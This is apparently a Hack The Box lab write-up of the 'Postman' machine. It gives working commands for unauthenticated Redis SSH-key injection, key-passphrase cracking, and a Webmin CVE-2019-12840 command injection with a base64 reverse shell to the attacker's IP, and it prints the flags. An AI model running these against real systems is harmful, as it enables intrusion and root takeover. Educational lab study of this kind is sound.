# Postman — Hack The Box Writeup

| Property       | Value                                                                                                                    |
| -------------- | ------------------------------------------------------------------------------------------------------------------------ |
| **Machine**    | Postman                                                                                                                  |
| **OS**         | Linux (Ubuntu 18.04.3 LTS, Kernel 4.15.0-58-generic)                                                                     |
| **IP**         | 10.129.109.184                                                                                                           |
| **Domain**     | —                                                                                                                        |
| **Difficulty** | Easy                                                                                                                     |
| **Author**     | PeterTheFlower / Pitiliti1                                                                                               |
| **Tags**       | Redis, Unauthenticated Redis, SSH Key Injection, Encrypted SSH Key Cracking, Credential Reuse, Webmin, CVE-2019-12840, Authenticated RCE |

---

## Summary

Postman is an Easy-difficulty Linux machine running Ubuntu 18.04 that exposes SSH, an Apache web server, an unauthenticated Redis instance, and a Webmin instance on port 10000. The web server hosts nothing but a static "coming soon" page, and the Webmin service is protected against unauthenticated exploitation (the obvious `CVE-2019-15107` path dead-ends because password changing is disabled). The real entry point is the Redis service on 6379, which requires no authentication — its `CONFIG SET` capabilities are abused to write an attacker-controlled SSH public key into the `redis` user's `authorized_keys`, granting an initial foothold.

From the `redis` shell, an encrypted SSH private key (`/opt/id_rsa.bak`) belonging to the user `Matt` is discovered. The weak passphrase (`computer2008`) is cracked offline with John the Ripper and reused successfully via `su Matt` — the cracked key cannot be used for SSH because `Matt` is explicitly listed in `DenyUsers`. Authenticating to Webmin as `Matt` exposes the Package Updates module, which is vulnerable to `CVE-2019-12840` — an authenticated command injection in the `u` parameter of `update.cgi` — yielding a root reverse shell.

---

## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.109.184
```

```
PORT      STATE SERVICE VERSION
22/tcp    open  ssh     OpenSSH 7.6p1 Ubuntu 4ubuntu0.3 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   2048 46:83:4f:f1:38:61:c0:1c:74:cb:b5:d1:4a:68:4d:77 (RSA)
|   256 2d:8d:27:d2:df:15:1a:31:53:05:fb:ff:f0:62:26:89 (ECDSA)
|_  256 ca:7c:82:aa:5a:d3:72:ca:8b:8a:38:3a:80:41:a0:45 (ED25519)
80/tcp    open  http    Apache httpd 2.4.29 ((Ubuntu))
| http-methods:
|_  Supported Methods: POST OPTIONS HEAD GET
|_http-favicon: Unknown favicon MD5: E234E3E8040EFB1ACD7028330A956EBF
|_http-server-header: Apache/2.4.29 (Ubuntu)
|_http-title: The Cyber Geek's Personal Website
6379/tcp  open  redis   Redis key-value store 4.0.9
10000/tcp open  http    MiniServ 1.910 (Webmin httpd)
| http-methods:
|  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Site doesn't have a title (text/html; Charset=iso-8859-1).
|_http-favicon: Unknown favicon MD5: 066AF1F6A59FCB67495B545A6B81F371
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
```

| Port    | State | Service | Version / Notes                       |
|:--------|:------|:--------|:--------------------------------------|
| 22/tcp  | open  | SSH     | OpenSSH 7.6p1 Ubuntu 4ubuntu0.3       |
| 80/tcp  | open  | HTTP    | Apache httpd 2.4.29 (Ubuntu)          |
| 6379/tcp| open  | Redis   | Redis key-value store 4.0.9           |
| 10000/tcp | open | HTTP    | MiniServ 1.910 (Webmin httpd)         |

> **Theory — Port Combination Analysis:**  
> This is an interesting mix. Apache on 80 is a normal web front, but two services stand out immediately: **Redis on 6379** and **Webmin on 10000**. Redis is a key-value store, and when exposed without authentication it is a textbook foothold vector — depending on the running user and its filesystem write access, `CONFIG SET dir` + `CONFIG SET dbfilename` + `SAVE` can drop an SSH `authorized_keys` file or even a cron job. **Webmin `MiniServ 1.910`** is a notoriously old version (2019-era) and is vulnerable to several CVEs, so it is worth keeping in the back pocket for privilege escalation once credentials are obtained.

### 1.2 Web Enumeration — HTTP 80

```bash
curl -I http://10.129.109.184:80
```

```
HTTP/1.1 200 OK
Date: Sat, 05 Dec 2026 10:30:27 GMT
Server: Apache/2.4.29 (Ubuntu)
Last-Modified: Sun, 25 Aug 2019 18:34:23 GMT
ETag: "f04-590f549ce0d74"
Accept-Ranges: bytes
Content-Length: 3844
Vary: Accept-Encoding
Content-Type: text/html
```

The site is a static "Cyber Geek's personal website, in construction, coming soon" placeholder:

![Cyber Geek's Landing Page — "coming soon" placeholder](images_writeup/landing_page.png)

Requesting a non-existent resource confirms the Apache server with a standard "Not Found" response:

![Resource Not Found — Apache 404 response](images_writeup/resource_not_found.png)

A directory bruteforce was run to confirm nothing interesting was hidden (the folders didn't contain any file that could help with the foothold):

```bash
ffuf -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -u http://10.129.109.184:80/FUZZ -t 80
```

```
upload                  [Status: 301, Size: 309, Words: 20, Lines: 10, Duration: 23ms]
css                     [Status: 301, Size: 306, Words: 20, Lines: 10, Duration: 23ms]
js                      [Status: 301, Size: 305, Words: 20, Lines: 10, Duration: 23ms]
images                  [Status: 301, Size: 309, Words: 20, Lines: 10, Duration: 2515ms]
fonts                   [Status: 301, Size: 308, Words: 20, Lines: 10, Duration: 25ms]
                        [Status: 200, Size: 3844, Words: 1027, Lines: 92, Duration: 27ms]
server-status           [Status: 403, Size: 298, Words: 22, Lines: 12, Duration: 26ms]
```

Only `server-status` is forbidden; the rest are the static asset directories (`css`, `js`, `images`, `fonts`) and a `upload` directory. Nothing here is exploitable — this is a dead end for web-based access.

### 1.3 Web Enumeration — Webmin on HTTP 10000

```bash
curl -I http://10.129.109.184:10000
```

```
HTTP/1.0 200 Document follows
Server: MiniServ/1.910
Date: Sat, 5 Dec 2026 10:37:18 GMT
Content-type: text/html; Charset=iso-8859-1
Connection: close
```

The service enforces SSL mode when browsing over plain HTTP:

![Webmin — SSL required prompt](images_writeup/webmin_ssl_required.png)

And the Webmin login page appears on `https://10.129.109.184:10000`:

![Webmin — Login page](images_writeup/webmin_login.png)

> **Theory — Webmin `MiniServ 1.910`:**  
> Webmin is a web-based system administration tool that runs as **root** by default (it needs to manage services, users, and packages). Version 1.910 dates to 2019 and is vulnerable to several high-impact CVEs, most notably `CVE-2019-15107` (unauthenticated RCE via `password_change.cgi`) and `CVE-2019-12840` (authenticated RCE via the Package Updates `update.cgi`). Because Webmin executes as root, any RCE through it is an instant root shell.

**Dead End — `CVE-2019-15107` (unauthenticated RCE) + NoSQLi login bypass:** The first instinct was to try a NoSQL injection authentication bypass on the Webmin login form — but that locked out the attacker IP. The next attempt was the well-known unauthenticated RCE `CVE-2019-15107`, since this exact `MiniServ/1.910` version is listed as vulnerable. The exploit request was sent:

```bash
curl -k -X POST 'https://127.0.0.1:10000/password_change.cgi' \
  -H 'Referer: https://127.0.0.1:10000/' \
  --data 'user=root&pam=&expired=2&old=test|id&new1=test2&new2=test2'
```

```
<h1>Error - Perl execution failed</h1>
<p>Password changing is not enabled! at /usr/share/webmin/password_change.cgi line 12.
</p>
```

The response `Password changing is not enabled!` shows that this particular Webmin install has the vulnerable path disabled — so `CVE-2019-15107` will not work here. This is a good reminder that "version says vulnerable" does not always mean "feature is enabled". We park Webmin for now and come back to it later with credentials.

### 1.4 Redis Enumeration — Redis 6379

```bash
nmap --script redis-info -sV -p 6379 10.129.109.184
```

```
PORT     STATE SERVICE VERSION
6379/tcp open  redis   Redis key-value store 4.0.9 (64 bits)
| redis-info:
|   Version: 4.0.9
|   Operating System: Linux 4.15.0-58-generic x86_64
|   Architecture: 64 bits
|   Process ID: 686
|   ...
|   Role: master
|   Bind addresses:
|     0.0.0.0
|_    10.10.15.197
```

The Redis instance responded to the `INFO` command without any authentication:

```bash
redis-cli -h 10.129.109.184 -p 6379
```

```
10.129.109.184:6379> INFO keyspace
# Keyspace
10.129.109.184:6379> DBSIZE
(integer) 0
10.129.109.184:6379> keys *
(empty array)
```

The database itself is empty (`DBSIZE` = 0, `keys *` empty), but **no authentication is required** — that is the critical finding. No password means we can issue privileged `CONFIG` commands, and `CONFIG` is exactly what the SSH key injection technique needs.

---

## 2. Initial Access — Redis Unauthenticated SSH Key Injection

### 2.1 The Attack

> **Theory — Redis `CONFIG SET` SSH Key Injection:**  
> Redis runs as a system user (here, `redis`) and can write its database dump (`dump.rdb`) to an arbitrary path via `CONFIG SET dir` and `CONFIG SET dbfilename`, then trigger it with `SAVE`. If the Redis process has write access to a user's `.ssh` directory, we can set `dbfilename` to `authorized_keys` and store an attacker-controlled SSH public key as a Redis value — Redis will write that value into `authorized_keys`, letting us SSH in as that user. The classic precondition is that the key must be padded with blank lines so the surrounding Redis payload does not corrupt the `authorized_keys` file format.

**Step 1 — Generate an SSH keypair and prepare the padded public key:**

```bash
ssh-keygen -t rsa
(echo -e "\n\n"; cat ~/.ssh/id_rsa.pub; echo -e "\n\n") > spaced_key.txt
```

**Step 2 — Inject the public key into Redis:**

```bash
cat spaced_key.txt | redis-cli -h 10.129.109.184 -x set ssh_key
# OK
```

**Step 3 — Point Redis at the `redis` user's `.ssh` directory and save as `authorized_keys`:**

```bash
redis-cli -h 10.129.109.184
```

```
10.129.109.184:6379> config set dir /var/lib/redis/.ssh
OK
10.129.109.184:6379> config set dbfilename "authorized_keys"
OK
10.129.109.184:6379> save
OK
10.129.109.184:6379> exit
```

**Step 4 — SSH in as `redis` using the private key:**

```bash
ssh -i .ssh/id_rsa redis@10.129.109.184
```

```
Welcome to Ubuntu 18.04.3 LTS (GNU/Linux 4.15.0-58-generic x86_64)
...
Last login: Mon Aug 26 03:04:25 2019 from 10.10.10.1
redis@Postman:~$
```

**Foothold obtained as `redis`.**

---

## 3. User Access — Encrypted SSH Key, Cracking, and Credential Reuse

### 3.1 Discovering Matt's Backup SSH Key

Enumerating the filesystem from the `redis` shell, an interesting file was found in `/opt`: a backup of an encrypted SSH private key belonging to `Matt`.

```bash
redis@Postman:~$ ls -la /opt
total 12
drwxr-xr-x  2 root root 4096 Sep 11  2019 .
drwxr-xr-x 22 root root 4096 Aug 25  2019 ..
-rwxr-xr-x  1 Matt Matt 1743 Aug 26  2019 id_rsa.bak
```

```bash
redis@Postman:~$ cat /opt/id_rsa.bak
-----BEGIN RSA PRIVATE KEY-----
Proc-Type: 4,ENCRYPTED
DEK-Info: DES-EDE3-CBC,73E9CEFBCCF5287C

JehA51I17rsCOOVqyWx+C8363IOBYXQ11Ddw/pr3L2A2NDtB7tvsXNyqKDghfQnX
...
-----END RSA PRIVATE KEY-----
```

The header `Proc-Type: 4,ENCRYPTED` tells us the key is passphrase-protected. The passphrase is likely weak, so offline cracking is the obvious next step.

### 3.2 Cracking the Key Passphrase

The encrypted key was saved locally as `matt_id_rsa`, converted to a John-compatible hash, and cracked against `rockyou.txt`:

```bash
ssh2john matt_id_rsa > matt_id_rsa.hash
john --wordlist=/usr/share/wordlists/rockyou.txt matt_id_rsa.hash
```

```
Loaded 1 password hash (SSH, SSH private key [MD5/bcrypt-pbkdf/[3]DES/AES 32/64])
...
computer2008     (matt_id_rsa)
1g 0:00:00:00 DONE (2026-12-05 13:17) 10.00g/s ...
```

**Cracked key passphrase:** `computer2008`

The passphrase was then stripped so the key could be used non-interactively:

```bash
cp matt_id_rsa matt_id_rsa_decrypted
ssh-keygen -p -f matt_id_rsa_decrypted -m PEM
```

**Dead End — SSH as `Matt` with the cracked key:** SSH access as `Matt` failed — both from the attacker machine using the decrypted key, and from the compromised `redis` account connecting to `localhost`. Checking the SSH configuration confirmed the reason:

```bash
cat /etc/ssh/sshd_config
```

```
DenyUsers Matt
```

`Matt` is explicitly denied in `sshd_config`, so no matter how many valid keys or passwords we have, the SSH daemon will never let him in. The key cracks but cannot be used for SSH.

### 3.3 Credential Reuse — `su Matt`

Since the cracked value `computer2008` is a *passphrase*, the natural question is: does Matt reuse this as his account password? From the `redis` shell, `su` does not go through `sshd`, so `DenyUsers` does not apply:

```bash
redis@Postman:/tmp$ su Matt
Password:
Matt@Postman:/tmp$
```

It worked. The password `computer2008` is valid for the local `Matt` account.

```bash
Matt@Postman:~$ cd /home/Matt
Matt@Postman:~$ cat user.txt
f8940ebb20d70d6eb4787f19e0992078
```

**🚩 User flag obtained.**

---

## 4. Privilege Escalation — Webmin Authenticated RCE (CVE-2019-12840)

### 4.1 Enumeration — Matt's Bash History

Reviewing `Matt`'s shell history surfaced a lot of clues about the environment — and, crucially, that Webmin and a local server were being tampered with:

```bash
Matt@Postman:~$ cat .bash_history
...
chmod u+s base64
...
su root
...
```

> **Theory — Checking `SUID` on `base64`:**  
> The history line `chmod u+s base64` hints that someone tried to make `base64` a SUID binary (a classic GTFOBins escalation). Before chasing bigger vectors, we verify whether it actually stuck.

**Dead End — SUID `base64`:** The flag was not actually set — `base64` is still a normal root-owned binary without the SUID bit:

```bash
Matt@Postman:~$ ls -la $(which base64)
-rwxr-xr-x 1 root root 39096 Jan 18  2018 /usr/bin/base64
```

So the SUID attempt from the history is a red herring — it either never persisted or was reverted. Moving on.

**To confirm if the webapp was run by root:**
```bash
Matt@Postman:~$ ps aux | grep root
```

```bash
root        799  0.0  3.2  95296 29492 ?        Ss   10:46   0:00 /usr/bin/perl /usr/share/webmin/miniserv.pl /etc/webmin/miniserv.conf
```

### 4.2 Returning to Webmin with Credentials

Remembering the `MiniServ 1.910` Webmin service from recon, and now holding the password `computer2008`, the login was retried — this time with valid credentials `Matt : computer2008`:

![Webmin — Logged in as Matt](images_writeup/webmin_logged_in_matt.png)

It worked. We now have an **authenticated** Webmin session — which opens up the *authenticated* Webmin attack surface that was inaccessible during the unauthenticated attempts in recon.

> **Theory — CVE-2019-12840 (Authenticated RCE via Package Updates):**  
> In Webmin ≤ 1.910, an authenticated user with access to the **Package Updates** module can inject arbitrary OS commands into the `u` parameter of `update.cgi`. The parameter is passed into a shell command that updates selected packages, without sanitization. Since Webmin (and therefore `update.cgi`) runs as **root**, the injected command executes as root. This is why the earlier unauthenticated `CVE-2019-15107` path being disabled did not matter — a separate, authenticated RCE exists in the same version.

### 4.3 Crafting the Payload

I had some problems with spaces and encoding, so the payload avoids literal spaces entirely by using `${IFS}` (which the shell expands to a space) and a base64-encoded reverse shell:

```
echo${IFS}YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xMC4xMC4xNS4xOTcvOTAwMSAwPiYx|base64${IFS}-d|bash
```

The base64 blob decodes to a bash reverse shell (`bash -i >& /dev/tcp/<attacker>/9001 0>&1`). It is also necessary to clear stale `dpkg` lock files first so the package update command does not abort before reaching the injected command. The final request chains three `u` parameters: two to remove the locks, and one to run the reverse shell:

```bash
curl -k -b 'redirect=1; testing=1; sid=31e38353c49c04fccbba8e3777f0f690' \
  -X POST 'https://10.129.109.184:10000/package-updates/update.cgi' \
  -H 'User-Agent: Mozilla/5.0 (X11; Linux i686; rv:52.0) Gecko/20100101 Firefox/52.0' \
  -H 'Connection: close' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'Referer: https://10.129.109.184:10000/package-updates/update.cgi?xnavigation=1' \
  -H 'X-Progressive-URL: https://127.0.0.1:10000/package-updates/update.cgi' \
  -H 'X-Requested-From: package-updates' \
  -H 'X-Requested-From-Tab: webmin' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'mode=updates&search=&u=apt/apt&u=;rm${IFS}-f${IFS}/var/lib/dpkg/lock-frontend;/apt' \
  --data 'mode=updates&search=&u=apt/apt&u=;rm${IFS}-f${IFS}/var/lib/dpkg/lock;/apt' \
  --data 'mode=updates&search=&u=apt/apt&u=;echo${IFS}YmFzaCAtaSA%2BJiAvZGV2L3RjcC8xMC4xMC4xNS4xOTcvOTAwMSAwPiYx|base64${IFS}-d|bash;/apt&ok_top=Update+Selected+Packages'
```

### 4.4 Catching the Root Shell

```bash
nc -nlvp 9001
```

```
Listening on 0.0.0.0 9001
Connection received on 10.129.109.184 60712
bash: cannot set terminal process group (799): Inappropriate ioctl for device
bash: no job control in this shell
root@Postman:/usr/share/webmin/package-updates/# cat /root/root.txt
167d84ded8d8777c0148cdeddc099729
```

**🚩 Root flag obtained: `167d84ded8d8777c0148cdeddc099729`**

---

## 5. Attack Path Summary

```
         ┌──────────────────────────┐
         │   Nmap Scan              │
         │   Ports: 22,80,6379,10000│
         └────────────┬─────────────┘
                      │
         ┌────────────▼─────────────┐
         │   Web (80) = static page │
         │   Webmin (10000) 1.910   │
         │   CVE-2019-15107 disabled│
         │   (dead end, no creds)   │
         └────────────┬─────────────┘
                      │
         ┌────────────▼─────────────┐
         │   Redis 6379 (no auth)   │
         │   CONFIG SET dir/        │
         │   dbfilename + SAVE      │
         │   ► authorized_keys drop │
         └────────────┬─────────────┘
                      │
         ┌────────────▼─────────────┐
         │   SSH as redis           │
         │   /opt/id_rsa.bak (Matt) │
         │   Crack → computer2008   │
         └────────────┬─────────────┘
                      │
                      │ SSH as Matt blocked (DenyUsers Matt)
                      ▼
         ┌──────────────────────────┐
         │   su Matt (password      │
         │   reuse)                 │
         │   ► 🚩 user.txt          │
         └────────────┬─────────────┘
                      │
         ┌────────────▼─────────────┐
         │   .bash_history (dead    │
         │   ends: SUID base64)     │
         │   Webmin login Matt:     │
         │   computer2008           │
         └────────────┬─────────────┘
                      │
         ┌────────────▼─────────────┐
         │   CVE-2019-12840         │
         │   Package Updates RCE    │
         │   (authenticated, root)  │
         │   ► 🚩 root.txt          │
         └───────────────────────────┘
```

---

## 6. Tools Used

| Tool              | Purpose                                                              |
|:------------------|:---------------------------------------------------------------------|
| **Nmap**          | Full TCP port scanning, service/version detection, `redis-info` script |
| **cURL**          | HTTP fingerprinting and crafting the Webmin exploit POST request     |
| **ffuf**          | Web directory bruteforcing on port 80                                |
| **redis-cli**     | Interacting with the unauthenticated Redis instance                  |
| **ssh-keygen**    | Generating the injection keypair and stripping the cracked passphrase |
| **ssh2john**      | Converting the encrypted SSH key to a John-crackable hash            |
| **John the Ripper** | Offline cracking of the encrypted `id_rsa.bak` passphrase         |
| **SSH**           | Logging in as `redis` with the injected/recovered key                |
| **su**            | Lateral movement to `Matt` via reused password                       |
| **Metasploit**    | Auxiliary Redis scanner (`scanner/redis/redis_server`) for `INFO`     |
| **Netcat**        | Catching the root reverse shell                                      |

---

## 7. Lessons Learned

1. **Unauthenticated Redis is an instant foothold** — With no `requirepass` set, `CONFIG SET dir` + `CONFIG SET dbfilename` + `SAVE` let us write an `authorized_keys` file as the `redis` user. Always check whether Redis is bound to `0.0.0.0` and passwordless; it is one of the most reliable initial-access vectors on Linux.

2. **A cracked key passphrase is also a password to test** — The decrypted key was useless for SSH because of `DenyUsers Matt`, but the *passphrase* (`computer2008`) was reused as Matt's actual account password and worked via `su`. Always separate "what the artifact is" from "what the secret inside it might unlock elsewhere."

3. **"Vulnerable version" ≠ "exploitable feature enabled"** — `MiniServ 1.910` is vulnerable to `CVE-2019-15107`, but the vulnerable `password_change.cgi` path was disabled (`Password changing is not enabled!`). Never stop at a single CVE for a version — look for alternate vectors, like the authenticated `CVE-2019-12840`.

4. **Bash history is a treasure map** — Matt's `.bash_history` revealed the SUID `base64` attempt (a dead end — the bit was never set), the use of the local server, and the broader Webmin context. Even the dead ends shaped the methodology: verifying the SUID claim saved us from chasing a non-existent path, and the Webmin context pointed straight at the password reuse.

5. **Dead ends are part of the path** — The NoSQLi login bypass (locked out the IP), `CVE-2019-15107` (feature disabled), SSH as Matt (DenyUsers), and the SUID `base64` (never actually set) were all dead ends. Each one narrowed the search space and ultimately funneled the attack toward the Webmin authenticated RCE that gave root.

---

## 8. References

- [HackTricks — Redis Pentesting (6379)](https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html)
- [HackTricks — Redis SSH Key Injection](https://book.hacktricks.wiki/en/network-services-pentesting/6379-pentesting-redis.html#ssh)
- [HackTricks — Webmin Pentesting (10000)](https://book.hacktricks.wiki/en/network-services-pentesting/pentesting-web/webmin.html)
- [Exploit-DB — Webmin 1.910 Package Updates RCE (CVE-2019-12840)](https://www.exploit-db.com/exploits/46984)
- [MITRE ATT&CK — T1190 (Exploit Public-Facing Application)](https://attack.mitre.org/techniques/T1190/)
- [MITRE ATT&CK — T1552.001 (Unsecured Credentials: Credentials in Files)](https://attack.mitre.org/techniques/T1552/001/)
- [MITRE ATT&CK — T1552.004 (Private Keys)](https://attack.mitre.org/techniques/T1552/004/)
- [MITRE ATT&CK — T1078 (Valid Accounts)](https://attack.mitre.org/techniques/T1078/)
- [GTFOBins — base64](https://gtfobins.github.io/gtfobins/base64/)
